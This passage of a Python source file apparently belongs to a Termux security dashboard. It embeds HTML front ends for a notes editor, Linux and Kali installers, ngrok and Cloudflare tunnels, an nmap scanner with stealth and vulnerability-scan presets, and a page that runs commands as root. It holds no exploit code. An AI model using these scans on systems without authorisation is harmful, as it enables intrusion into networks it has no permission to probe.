    document.getElementById('title-' + p).value = key;
    document.getElementById('lang-' + p).value = note.lang || 'txt';
    updateLang(p);
    onEdit(p);
    closeModal('modal-notes');
    toast('CARREGADO: ' + key);
  }

  function deleteNote(key) {
    if (confirm('Deletar nota "' + key + '"?')) {
      delete notes[key];
      localStorage.setItem('ps_notes', JSON.stringify(notes));
      updateNotesCount();
      renderModalList();
      toast('DELETADO');
    }
  }

  function exportNote() {
    const p = activePanel;
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder || !ta.value.trim()) { toast('VAZIO'); return; }
    const title = document.getElementById('title-' + p).value || 'nota';
    const blob = new Blob([ta.value], {type: 'text/plain'});
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = title;
    a.click();
    toast('EXPORTADO: ' + title);
  }

  function clearActive() {
    const p = activePanel;
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder || !ta.value.trim()) { toast('JÁ ESTÁ VAZIO'); return; }
    if (confirm('Limpar painel ' + p.toUpperCase() + '?')) {
      ta.value = '';
      ta._placeholder = false;
      setPlaceholder(p);
      onEdit(p);
      toast('LIMPO');
    }
  }

  function setPlaceholder(p) {
    const ta = document.getElementById('editor-' + p);
    if (!ta.value || ta.value === '') {
      ta.style.color = '#6b00c860';
      ta._placeholder = true;
      ta.value = (p === 'a') ? '# PS.Notes - escreva suas anotações...' : '# Painel B - compare ou cole aqui...';
      updateLineNumbers(p);
    }
  }
  function clearPlaceholder(p) {
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder && ta.value) {
      ta.style.color = '';
      ta._placeholder = false;
      if (ta.value.startsWith('#')) ta.value = '';
      onEdit(p);
    }
  }
  document.getElementById('editor-a').addEventListener('focus', () => clearPlaceholder('a'));
  document.getElementById('editor-b').addEventListener('focus', () => clearPlaceholder('b'));

  function toggleSplit() {
    splitMode = !splitMode;
    const pb = document.getElementById('panel-b');
    const div = document.getElementById('divider');
    if (splitMode) {
      pb.style.display = 'flex';
      div.style.display = 'block';
      toast('SPLIT VIEW ATIVADO');
    } else {
      pb.style.display = 'none';
      div.style.display = 'none';
      setActive('a');
      toast('SINGLE VIEW');
    }
  }

  function closePanel(p) {
    if (p === 'b' && splitMode) { toggleSplit(); return; }
    if (p === 'a' && splitMode) {
      // promove painel B para A
      document.getElementById('editor-a').value = document.getElementById('editor-b').value;
      document.getElementById('title-a').value = document.getElementById('title-b').value;
      document.getElementById('editor-b').value = '';
      onEdit('a');
      onEdit('b');
      toggleSplit();
      toast('PAINEL B promovido para A');
    }
  }

  // arraste do divisor
  function startDrag(e) {
    dragging = true;
    document.getElementById('divider').classList.add('dragging');
    document.addEventListener('mousemove', doDrag);
    document.addEventListener('mouseup', stopDrag);
  }
  function doDrag(e) {
    if (!dragging) return;
    const ws = document.getElementById('workspace');
    const rect = ws.getBoundingClientRect();
    let aFlex = ((e.clientX - rect.left) / (rect.width - 5)) * 100;
    aFlex = Math.min(80, Math.max(20, aFlex));
    document.getElementById('panel-a').style.flex = aFlex + ' 1 0';
    document.getElementById('panel-b').style.flex = (100 - aFlex) + ' 1 0';
  }
  function stopDrag() {
    dragging = false;
    document.getElementById('divider').classList.remove('dragging');
    document.removeEventListener('mousemove', doDrag);
    document.removeEventListener('mouseup', stopDrag);
  }

  // criptografia AES-GCM (funcional)
  async function getKeyFromPassword(password, salt) {
    const enc = new TextEncoder();
    const keyMaterial = await crypto.subtle.importKey("raw", enc.encode(password), "PBKDF2", false, ["deriveKey"]);
    return crypto.subtle.deriveKey(
      { name: "PBKDF2", salt: salt, iterations: 100000, hash: "SHA-256" },
      keyMaterial,
      { name: "AES-GCM", length: 256 },
      false,
      ["encrypt", "decrypt"]
    );
  }
  async function encryptText(plainText, password) {
    const enc = new TextEncoder();
    const salt = crypto.getRandomValues(new Uint8Array(16));
    const iv = crypto.getRandomValues(new Uint8Array(12));
    const key = await getKeyFromPassword(password, salt);
    const encrypted = await crypto.subtle.encrypt({ name: "AES-GCM", iv: iv }, key, enc.encode(plainText));
    const result = new Uint8Array(salt.length + iv.length + encrypted.byteLength);
    result.set(salt, 0);
    result.set(iv, salt.length);
    result.set(new Uint8Array(encrypted), salt.length + iv.length);
    return btoa(String.fromCharCode(...result));
  }
  async function decryptText(encryptedBase64, password) {
    const binary = atob(encryptedBase64);
    const data = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) data[i] = binary.charCodeAt(i);
    const salt = data.slice(0, 16);
    const iv = data.slice(16, 28);
    const ciphertext = data.slice(28);
    const key = await getKeyFromPassword(password, salt);
    const decrypted = await crypto.subtle.decrypt({ name: "AES-GCM", iv: iv }, key, ciphertext);
    return new TextDecoder().decode(decrypted);
  }
  async function encryptCurrent() {
    const p = activePanel;
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder || !ta.value.trim()) { toast('NADA PARA CRIPTOGRAFAR'); return; }
    const senha = prompt('🔒 DIGITE A SENHA PARA CRIPTOGRAFAR:');
    if (!senha) return;
    try {
      const encrypted = await encryptText(ta.value, senha);
      ta.value = encrypted;
      onEdit(p);
      toast('NOTA CRIPTOGRAFADA!');
    } catch(e) { toast('ERRO NA CRIPTOGRAFIA'); }
  }
  async function decryptCurrent() {
    const p = activePanel;
    const ta = document.getElementById('editor-' + p);
    if (ta._placeholder || !ta.value.trim()) { toast('NADA PARA DESCRIPTOGRAFAR'); return; }
    const senha = prompt('🔓 DIGITE A SENHA PARA DESCRIPTOGRAFAR:');
    if (!senha) return;
    try {
      const decrypted = await decryptText(ta.value, senha);
      ta.value = decrypted;
      onEdit(p);
      toast('NOTA DESCRIPTOGRAFADA!');
    } catch(e) { toast('SENHA INCORRETA OU DADOS INVÁLIDOS'); }
  }

  // relógio
  function updateClock() {
    document.getElementById('sb-time').innerText = new Date().toLocaleTimeString('pt-BR');
  }

  // Inicialização
  setPlaceholder('a');
  setPlaceholder('b');
  restoreDrafts();
  updateNotesCount();
  setActive('a');
  setInterval(updateClock, 1000);
  updateClock();
  document.getElementById('modal-notes').addEventListener('click', e => { if (e.target === document.getElementById('modal-notes')) closeModal('modal-notes'); });
  window.startDrag = startDrag;
  window.toggleSplit = toggleSplit;
  window.saveCurrentNote = saveCurrentNote;
  window.openSaveModal = openSaveModal;
  window.clearActive = clearActive;
  window.exportNote = exportNote;
  window.encryptCurrent = encryptCurrent;
  window.decryptCurrent = decryptCurrent;
  window.closePanel = closePanel;
  window.insertSnippet = insertSnippet;
  window.updateLang = updateLang;
  window.copyPanel = copyPanel;
  window.handleTab = handleTab;
  window.setActive = setActive;
  window.onEdit = onEdit;
  window.syncScroll = syncScroll;
  window.loadNote = loadNote;
  window.deleteNote = deleteNote;
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# LINUX MANAGER (proot-distro)
# ------------------------------------------------------------
LINUX_MANAGER_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PeekSecurity — Distros Linux</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; padding: 20px; }
        .container { max-width: 800px; margin:0 auto; }
        h1 { text-align: center; text-shadow:0 0 6px #a855f7; }
        .status-bar { display: flex; justify-content: space-between; background: #0f0018; border:1px solid #6b00c8; border-radius: 16px; padding: 8px 12px; margin-bottom: 20px; }
        .distro-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(200px,1fr)); gap: 16px; margin-bottom: 20px; }
        .distro-card { background: #0f0018; border:1px solid #6b00c8; border-radius: 16px; padding: 12px; }
        .distro-card h3 { color: #c084fc; }
        button { background:#6b00c820; border:1px solid #6b00c8; color: #d8b4fe; padding: 6px; border-radius: 40px; width:100%; margin-top: 6px; cursor: pointer; }
        button:hover { background:#6b00c860; }
        .console { background:#00000066; border:1px solid #6b00c8; border-radius: 16px; padding: 12px; max-height: 250px; overflow-y: auto; font-size:0.7rem; white-space:pre-wrap; }
        .back-link { display:inline-block; margin-top:20px; color: #c084fc; text-decoration:none; }
    </style>
</head>
<body>
<div class="container">
    <h1>🐧 Linux Distros</h1>
    <div class="status-bar"><div>proot-distro</div><div id="statusText">Verificando...</div></div>
    <div id="distroGrid" class="distro-grid">Carregando...</div>
    <div class="console" id="console"></div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    let installed = new Set();
    const consoleDiv = document.getElementById('console');
    function log(msg, type='info') {
        const line = document.createElement('div');
        line.style.color = type==='error'?'#f87171': type==='success'?'#4ade80':'#d8b4fe';
        line.innerText = `[${new Date().toLocaleTimeString()}] ${msg}`;
        consoleDiv.appendChild(line);
        consoleDiv.scrollTop = consoleDiv.scrollHeight;
    }
    async function checkProot() {
        try {
            let r = await fetch('/linux/check-proot');
            let data = await r.json();
            if(data.installed) {
                document.getElementById('statusText').innerText = '✅ pronto';
                loadDistros();
            } else {
                document.getElementById('statusText').innerHTML = '<button onclick="installProot()">Instalar proot-distro</button>';
            }
        } catch(e) { log('Erro: '+e.message,'error'); }
    }
    async function installProot() {
        log('Instalando proot-distro...');
        let resp = await fetch('/linux/install-proot', {method:'POST'});
        let reader = resp.body.getReader();
        let decoder = new TextDecoder();
        while(true) {
            let {done, value} = await reader.read();
            if(done) break;
            log(decoder.decode(value));
        }
        checkProot();
    }
    async function loadDistros() {
        try {
            let r = await fetch('/linux/list-distros');
            let distros = await r.json();
            if(distros.error) throw new Error(distros.error);
            let installedR = await fetch('/linux/installed');
            let installedData = await installedR.json();
            installed = new Set(installedData.installed);
            renderDistros(distros);
        } catch(e) { log('Erro: '+e.message,'error'); }
    }
    function renderDistros(distros) {
        let grid = document.getElementById('distroGrid');
        if(!distros.length) { grid.innerHTML='<div>Nenhuma distro encontrada</div>'; return; }
        grid.innerHTML = '';
        for(let d of distros) {
            let isInst = installed.has(d.alias);
            let card = document.createElement('div');
            card.className = 'distro-card';
            card.innerHTML = '<h3>'+d.name+'</h3><div>'+(isInst ? '✅ Instalado' : '⬜ Não instalado')+'</div>';
            if(!isInst) card.innerHTML += '<button class="btn-install" data-alias="'+d.alias+'">📥 Instalar</button>';
            if(isInst) card.innerHTML += '<button class="btn-login" data-alias="'+d.alias+'">🚀 Iniciar</button><button class="btn-remove" data-alias="'+d.alias+'">🗑️ Remover</button>';
            grid.appendChild(card);
        }
        document.querySelectorAll('.btn-install').forEach(btn=>btn.addEventListener('click',()=>installDistro(btn.dataset.alias)));
        document.querySelectorAll('.btn-login').forEach(btn=>btn.addEventListener('click',()=>loginDistro(btn.dataset.alias)));
        document.querySelectorAll('.btn-remove').forEach(btn=>btn.addEventListener('click',()=>removeDistro(btn.dataset.alias)));
    }
    async function installDistro(alias) { log(`Instalando ${alias}...`); let resp = await fetch('/linux/install', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({distro:alias})}); let reader = resp.body.getReader(); let decoder = new TextDecoder(); while(true) { let {done,value} = await reader.read(); if(done) break; log(decoder.decode(value)); } await loadDistros(); }
    async function loginDistro(alias) { log(`Iniciando ${alias}... (use 'exit')`); let resp = await fetch('/linux/login', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({distro:alias})}); let reader = resp.body.getReader(); let decoder = new TextDecoder(); while(true) { let {done,value} = await reader.read(); if(done) break; log(decoder.decode(value)); } }
    async function removeDistro(alias) { if(!confirm(`Remover ${alias}?`)) return; log(`Removendo ${alias}...`); let resp = await fetch('/linux/remove', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({distro:alias})}); let reader = resp.body.getReader(); let decoder = new TextDecoder(); while(true) { let {done,value} = await reader.read(); if(done) break; log(decoder.decode(value)); } await loadDistros(); }
    checkProot();
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# KALI LINUX MANAGER
# ------------------------------------------------------------
KALI_MANAGER_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PeekSecurity — Kali Linux</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; padding: 20px; }
        .container { max-width: 700px; margin:0 auto; }
        h1 { text-align: center; text-shadow:0 0 6px #a855f7; }
        .card { background: #110020; border:1px solid #6b00c8; border-radius: 24px; padding: 20px; margin-bottom:20px; }
        button { background:#6b00c820; border:1px solid #6b00c8; color:#d8b4fe; padding:10px 16px; border-radius:40px; cursor:pointer; width:100%; margin-top:8px; }
        button:hover { background:#6b00c860; }
        .console { background:#00000066; border:1px solid #6b00c8; border-radius:16px; padding:12px; max-height:300px; overflow-y:auto; font-size:0.7rem; white-space:pre-wrap; margin-top:16px; }
        .back-link { display:inline-block; margin-top:20px; color:#c084fc; text-decoration:none; }
    </style>
</head>
<body>
<div class="container">
    <h1>🐉 Kali Linux (NetHunter Rootless)</h1>
    <div class="card">
        <div id="statusText">Verificando...</div>
        <button id="installBtn" onclick="installKali()">📥 INSTALAR KALI</button>
        <button id="loginBtn" onclick="loginKali()" style="display:none;">🚀 INICIAR KALI</button>
        <button id="removeBtn" onclick="removeKali()" style="display:none;">🗑️ REMOVER KALI</button>
    </div>
    <div class="console" id="console"></div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    const consoleDiv = document.getElementById('console');
    const statusTextDiv = document.getElementById('statusText');
    const installBtn = document.getElementById('installBtn');
    const loginBtn = document.getElementById('loginBtn');
    const removeBtn = document.getElementById('removeBtn');
    function log(msg, type='info') { const line = document.createElement('div'); line.style.color = type==='error'?'#f87171': type==='success'?'#4ade80':'#d8b4fe'; line.innerText = `[${new Date().toLocaleTimeString()}] ${msg}`; consoleDiv.appendChild(line); consoleDiv.scrollTop = consoleDiv.scrollHeight; }
    async function checkKali() { try { let r = await fetch('/kali/status'); let data = await r.json(); if(data.installed) { statusTextDiv.innerText = '✅ Instalado'; installBtn.style.display='none'; loginBtn.style.display='block'; removeBtn.style.display='block'; } else { statusTextDiv.innerText = '❌ Não instalado'; installBtn.style.display='block'; loginBtn.style.display='none'; removeBtn.style.display='none'; } } catch(e) { log('Erro: '+e.message, 'error'); } }
    async function installKali() { log('Instalando Kali...'); installBtn.disabled=true; installBtn.innerText='INSTALANDO...'; try { let resp=await fetch('/kali/install',{method:'POST'}); let reader=resp.body.getReader(); let decoder=new TextDecoder(); while(true){let{done,value}=await reader.read(); if(done)break; log(decoder.decode(value)); } log('✅ Instalação finalizada!','success'); await checkKali(); } catch(e){log('❌ Erro na instalação: '+e.message,'error');} finally{installBtn.disabled=false;installBtn.innerText='📥 INSTALAR KALI';} }
    async function loginKali() { log('Iniciando Kali...'); loginBtn.disabled=true; try{let resp=await fetch('/kali/login',{method:'POST'}); let reader=resp.body.getReader(); let decoder=new TextDecoder(); while(true){let{done,value}=await reader.read(); if(done)break; log(decoder.decode(value));}} catch(e){log('Erro: '+e.message,'error');} finally{loginBtn.disabled=false;} }
    async function removeKali() { if(!confirm('Remover Kali?')) return; log('Removendo Kali...'); removeBtn.disabled=true; try{let resp=await fetch('/kali/remove',{method:'POST'}); let reader=resp.body.getReader(); let decoder=new TextDecoder(); while(true){let{done,value}=await reader.read(); if(done)break; log(decoder.decode(value));} log('✅ Kali removido!','success'); await checkKali();} catch(e){log('Erro: '+e.message,'error');} finally{removeBtn.disabled=false;} }
    checkKali();
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# TÚNEIS (ngrok + cloudflare)
# ------------------------------------------------------------
TUNNELS_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PeekSecurity — Túneis</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; padding: 20px; }
        .container { max-width: 800px; margin:0 auto; }
        h1 { text-align: center; text-shadow:0 0 6px #a855f7; }
        .tabs { display: flex; gap: 8px; margin-bottom: 20px; border-bottom: 1px solid #6b00c8; }
        .tab { padding: 10px 20px; cursor: pointer; background: transparent; border: none; color: #7c3aed88; font-family: monospace; }
        .tab.active { color: #c084fc; border-bottom: 2px solid #a855f7; }
        .panel { display: none; background: #110020; border:1px solid #6b00c8; border-radius:24px; padding:20px; margin-bottom:20px; }
        .panel.active-panel { display: block; }
        .status-bar { display: flex; justify-content: space-between; margin-bottom:16px; padding:8px 12px; background:#0f0018; border-radius:16px; }
        .btn-group { display: flex; gap: 12px; margin:16px 0; flex-wrap:wrap; }
        button { background:#6b00c820; border:1px solid #6b00c8; color:#d8b4fe; padding:8px 16px; border-radius:40px; cursor:pointer; }
        button:hover { background:#6b00c860; box-shadow:0 0 8px #a855f7; }
        input { background:transparent; border:1px solid #6b00c8; color:#d8b4fe; padding:8px 12px; border-radius:40px; font-family:monospace; }
        .console { background:#00000066; border:1px solid #6b00c8; border-radius:16px; padding:12px; max-height:250px; overflow-y:auto; font-size:0.7rem; white-space:pre-wrap; margin-top:16px; }
        .back-link { display:inline-block; margin-top:20px; color:#c084fc; text-decoration:none; }
    </style>
</head>
<body>
<div class="container">
    <h1>🔌 TÚNEIS SEGUROS</h1>
    <div class="tabs"><button class="tab active" data-tab="ngrok">🌐 ngrok</button><button class="tab" data-tab="cloudflare">☁️ Cloudflare</button></div>
    <div id="ngrok-panel" class="panel active-panel">
        <div class="status-bar"><div>Status: <span id="ngrokStatusText">Verificando...</span></div><div>Porta: <input type="number" id="ngrokPort" value="5000" style="width:80px;"></div></div>
        <div><input type="text" id="ngrokToken" placeholder="Seu authtoken ngrok (opcional)"><button onclick="setNgrokToken()">✅ Token</button></div>
        <div class="btn-group"><button onclick="installNgrok()">📥 Instalar ngrok</button><button onclick="startNgrok()">🚀 Iniciar</button><button onclick="stopNgrok()">⏹️ Parar</button></div>
        <div id="ngrokUrl" style="display:none;">URL: <strong id="ngrokUrlSpan"></strong> <button onclick="copyUrl('ngrokUrlSpan')">📋</button></div>
        <div class="console" id="ngrokConsole"></div>
    </div>
    <div id="cloudflare-panel" class="panel">
        <div class="status-bar"><div>Status: <span id="cfStatusText">Verificando...</span></div><div>Porta: <input type="number" id="cfPort" value="5000" style="width:80px;"></div></div>
        <div class="btn-group"><button onclick="installCloudflared()">📥 Instalar cloudflared</button><button onclick="startCloudflare()">🚀 Iniciar</button><button onclick="stopCloudflare()">⏹️ Parar</button></div>
        <div id="cfUrl" style="display:none;">URL: <strong id="cfUrlSpan"></strong> <button onclick="copyUrl('cfUrlSpan')">📋</button></div>
        <div class="console" id="cfConsole"></div>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    document.querySelectorAll('.tab').forEach(tab=>{tab.addEventListener('click',()=>{document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));tab.classList.add('active');document.querySelectorAll('.panel').forEach(p=>p.classList.remove('active-panel'));document.getElementById(tab.dataset.tab+'-panel').classList.add('active-panel');});});
    function log(consoleId,msg){let d=document.getElementById(consoleId);let l=document.createElement('div');l.innerText=`[${new Date().toLocaleTimeString()}] ${msg}`;d.appendChild(l);d.scrollTop=d.scrollHeight;}
    async function fetchStatus(endpoint,statusId,startBtn,stopBtn,installBtn){try{let r=await fetch(endpoint);let d=await r.json();if(d.installed){if(installBtn)installBtn.disabled=true;if(d.running){document.getElementById(statusId).innerText='✅ Túnel ativo';startBtn.disabled=true;stopBtn.disabled=false;}else{document.getElementById(statusId).innerText='⚠️ Instalado, inativo';startBtn.disabled=false;stopBtn.disabled=true;}}else{document.getElementById(statusId).innerText='❌ Não instalado';if(installBtn)installBtn.disabled=false;startBtn.disabled=true;stopBtn.disabled=true;}}catch(e){console.error(e);}}
    async function installNgrok(){log('ngrokConsole','Instalando ngrok...');let resp=await fetch('/tunnels/ngrok/install',{method:'POST'});let reader=resp.body.getReader();let decoder=new TextDecoder();while(true){let{done,value}=await reader.read();if(done)break;log('ngrokConsole',decoder.decode(value));}updateNgrokStatus();}
    async function setNgrokToken(){let token=document.getElementById('ngrokToken').value;if(!token)return;let resp=await fetch('/tunnels/ngrok/set-token',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({token})});let data=await resp.json();log('ngrokConsole',data.success?'Token configurado':'Erro: '+data.error);}
    async function startNgrok(){let port=document.getElementById('ngrokPort').value;log('ngrokConsole','Iniciando ngrok na porta '+port);let resp=await fetch('/tunnels/ngrok/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({port})});let reader=resp.body.getReader();let decoder=new TextDecoder();while(true){let{done,value}=await reader.read();if(done)break;let chunk=decoder.decode(value);log('ngrokConsole',chunk);let m=chunk.match(/https?:\/\/[a-zA-Z0-9.-]+\.ngrok\.io/);if(m){document.getElementById('ngrokUrlSpan').innerText=m[0];document.getElementById('ngrokUrl').style.display='block';}}updateNgrokStatus();}
    async function stopNgrok(){await fetch('/tunnels/ngrok/stop',{method:'POST'});document.getElementById('ngrokUrl').style.display='none';updateNgrokStatus();}
    async function updateNgrokStatus(){await fetchStatus('/tunnels/ngrok/status','ngrokStatusText',document.querySelector('#ngrok-panel button:nth-of-type(2)'),document.querySelector('#ngrok-panel button:nth-of-type(3)'),document.querySelector('#ngrok-panel button:nth-of-type(1)'));}
    async function installCloudflared(){log('cfConsole','Instalando cloudflared...');let resp=await fetch('/tunnels/cloudflare/install',{method:'POST'});let reader=resp.body.getReader();let decoder=new TextDecoder();while(true){let{done,value}=await reader.read();if(done)break;log('cfConsole',decoder.decode(value));}updateCloudflareStatus();}
    async function startCloudflare(){let port=document.getElementById('cfPort').value;log('cfConsole','Iniciando Cloudflare na porta '+port);let resp=await fetch('/tunnels/cloudflare/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({port})});let reader=resp.body.getReader();let decoder=new TextDecoder();while(true){let{done,value}=await reader.read();if(done)break;let chunk=decoder.decode(value);log('cfConsole',chunk);let m=chunk.match(/https?:\/\/[a-zA-Z0-9.-]+\.trycloudflare\.com/);if(m){document.getElementById('cfUrlSpan').innerText=m[0];document.getElementById('cfUrl').style.display='block';}}updateCloudflareStatus();}
    async function stopCloudflare(){await fetch('/tunnels/cloudflare/stop',{method:'POST'});document.getElementById('cfUrl').style.display='none';updateCloudflareStatus();}
    async function updateCloudflareStatus(){await fetchStatus('/tunnels/cloudflare/status','cfStatusText',document.querySelector('#cloudflare-panel button:nth-of-type(2)'),document.querySelector('#cloudflare-panel button:nth-of-type(3)'),document.querySelector('#cloudflare-panel button:nth-of-type(1)'));}
    function copyUrl(id){let t=document.getElementById(id).innerText;navigator.clipboard.writeText(t);alert('Copiado: '+t);}
    setInterval(()=>{updateNgrokStatus();updateCloudflareStatus();},5000);
    updateNgrokStatus();updateCloudflareStatus();
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# NMAP SCANNER
# ------------------------------------------------------------
NMAP_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.NMAP — Scanner de Redes</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; padding: 20px; }
        .container { max-width: 900px; margin:0 auto; }
        h1 { text-align: center; text-shadow:0 0 6px #a855f7; }
        .card { background: #110020; border:1px solid #6b00c8; border-radius:24px; padding:20px; margin-bottom:20px; }
        .input-group { display: flex; gap:12px; flex-wrap:wrap; margin-bottom:20px; }
        input, select { background:transparent; border:1px solid #6b00c8; color:#d8b4fe; padding:10px 16px; border-radius:40px; flex:1; }
        .options-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(200px,1fr)); gap:12px; margin:20px 0; }
        button { background:#6b00c820; border:1px solid #6b00c8; color:#d8b4fe; padding:10px 20px; border-radius:40px; cursor:pointer; }
        button:hover { background:#6b00c860; box-shadow:0 0 8px #a855f7; }
        .console { background:#00000066; border:1px solid #6b00c8; border-radius:20px; padding:16px; max-height:450px; overflow-y:auto; font-size:0.75rem; white-space:pre-wrap; margin-top:20px; }
        .back-link { display:inline-block; margin-top:20px; color:#c084fc; text-decoration:none; }
    </style>
</head>
<body>
<div class="container">
    <h1>🔍 PS.NMAP — Scanner de Redes</h1>
    <div class="card">
        <div class="input-group"><input type="text" id="target" placeholder="IP ou domínio"><select id="scanType"><option value="ping">1 Ping Scan</option><option value="comum">2 Portas Comuns</option><option value="completo">3 Portas Completo</option><option value="versoes">4 Detecção de Versões</option><option value="os">5 Detecção de SO</option><option value="agressivo">6 Scan Agressivo</option><option value="silencioso">7 Scan Silencioso (SYN)</option><option value="vuln">8 Vulnerabilidades</option><option value="custom">9 Scan Personalizado</option></select></div>
        <div id="customDiv" style="display:none;"><input type="text" id="customParams" placeholder="Parâmetros do nmap"></div>
        <div class="options-grid"><div><input type="checkbox" id="portsOpt"> Portas: <input type="text" id="portsValue" placeholder="22,80,443"></div><div><input type="checkbox" id="verbose"> -v</div><div><input type="checkbox" id="reason"> --reason</div><div><input type="checkbox" id="openOnly"> --open</div><div>Timing: <select id="timing"><option value="">Normal</option><option value="-T0">Paranoid</option><option value="-T1">Sneaky</option><option value="-T2">Polite</option><option value="-T3">Normal</option><option value="-T4">Aggressive</option><option value="-T5">Insane</option></select></div></div>
        <button onclick="startScan()">▶ INICIAR SCAN</button>
    </div>
    <div class="console" id="resultArea"></div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    const scanSelect = document.getElementById('scanType');
    scanSelect.addEventListener('change',()=>{document.getElementById('customDiv').style.display = (scanSelect.value==='custom')?'block':'none';});
    const consoleDiv = document.getElementById('resultArea');
    function log(msg){let line=document.createElement('div');line.innerText=msg;consoleDiv.appendChild(line);consoleDiv.scrollTop=consoleDiv.scrollHeight;}
    async function startScan(){
        let target = document.getElementById('target').value.trim();
        if(!target){alert('Digite o alvo!');return;}
        let option = { target:target, scanType:scanSelect.value };
        if(document.getElementById('portsOpt').checked) option.ports = document.getElementById('portsValue').value;
        option.verbose = document.getElementById('verbose').checked;
        option.reason = document.getElementById('reason').checked;
        option.openOnly = document.getElementById('openOnly').checked;
        option.timing = document.getElementById('timing').value;
        if(scanSelect.value==='custom') option.customParams = document.getElementById('customParams').value;
        consoleDiv.innerHTML = '';
        log(`🔎 Iniciando scan contra ${target}...`);
        try{
            let resp = await fetch('/nmap/scan', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(option) });
            let reader = resp.body.getReader();
            let decoder = new TextDecoder();
            while(true){
                let {done, value} = await reader.read();
                if(done) break;
                log(decoder.decode(value));
            }
        } catch(e){ log('❌ Erro: '+e.message); }
    }
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# ROOT (ps.sudo) – com caminho absoluto
# ------------------------------------------------------------
SUDO_HTML = r"""
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PS.Sudo — Root no Termux</title>
    <style>
        body { background: #0a0010; color: #d8b4fe; font-family: monospace; padding: 20px; }
        .container { max-width: 800px; margin:0 auto; }
        h1 { text-align: center; text-shadow:0 0 6px #a855f7; }
        .card { background: #110020; border:1px solid #6b00c8; border-radius:24px; padding:20px; margin-bottom:20px; }
        .btn-group { display: flex; gap:12px; flex-wrap:wrap; margin-bottom:20px; }
        button { background:#6b00c820; border:1px solid #6b00c8; color:#d8b4fe; padding:10px 20px; border-radius:40px; cursor:pointer; }
        button:hover { background:#6b00c860; }
        .info-block { background:#0f0018; border-left:3px solid #a855f7; padding:12px; margin-bottom:20px; white-space:pre-wrap; }
        .cmd-area { display: flex; gap:12px; margin:20px 0; flex-wrap:wrap; }
        input { flex:3; background:transparent; border:1px solid #6b00c8; color:#d8b4fe; padding:10px 16px; border-radius:40px; }
        .console { background:#00000066; border:1px solid #6b00c8; border-radius:16px; padding:16px; max-height:400px; overflow-y:auto; font-size:0.75rem; white-space:pre-wrap; margin-top:20px; }
        .back-link { display:inline-block; margin-top:20px; color:#c084fc; text-decoration:none; }
    </style>
</head>
<body>
<div class="container">
    <h1>👑 PS.Sudo – Root no Termux</h1>
    <div class="card">
        <div class="btn-group"><button onclick="checkRoot()">🔍 Verificar Root</button><button onclick="getInfo()">📋 Info do Ambiente</button></div>
        <div class="info-block" id="infoArea">Clique nos botões acima para obter informações.</div>
        <div class="cmd-area"><input type="text" id="cmdInput" placeholder="Comando como root (ex: id, whoami)"><button onclick="execRootCmd()">⚡ Executar como Root</button></div>
        <div class="console" id="resultArea"></div>
    </div>
    <a href="/" class="back-link">← Dashboard</a>
</div>
<script>
    const infoDiv = document.getElementById('infoArea'); const resultDiv = document.getElementById('resultArea');
    function log(msg,type){let line=document.createElement('div');line.style.color=type==='error'?'#f87171':type==='success'?'#4ade80':'#d8b4fe';line.innerText=msg;resultDiv.appendChild(line);resultDiv.scrollTop=resultDiv.scrollHeight;}
    async function checkRoot(){infoDiv.innerHTML='⏳ Verificando...';try{let r=await fetch('/sudo/check');let d=await r.json();if(d.installed&&d.root_ok){infoDiv.innerHTML='✅ '+d.message;log('✅ Root funcional!','success');}else{infoDiv.innerHTML='❌ '+d.message;log('❌ Root não disponível','error');}}catch(e){infoDiv.innerHTML='Erro na comunicação';}}
    async function getInfo(){infoDiv.innerHTML='⏳ Coletando informações...';try{let r=await fetch('/sudo/info');let d=await r.json();if(d.info)infoDiv.innerHTML='<pre>'+d.info+'</pre>';else infoDiv.innerHTML='Erro: '+d.error;}catch(e){infoDiv.innerHTML='Erro';}}
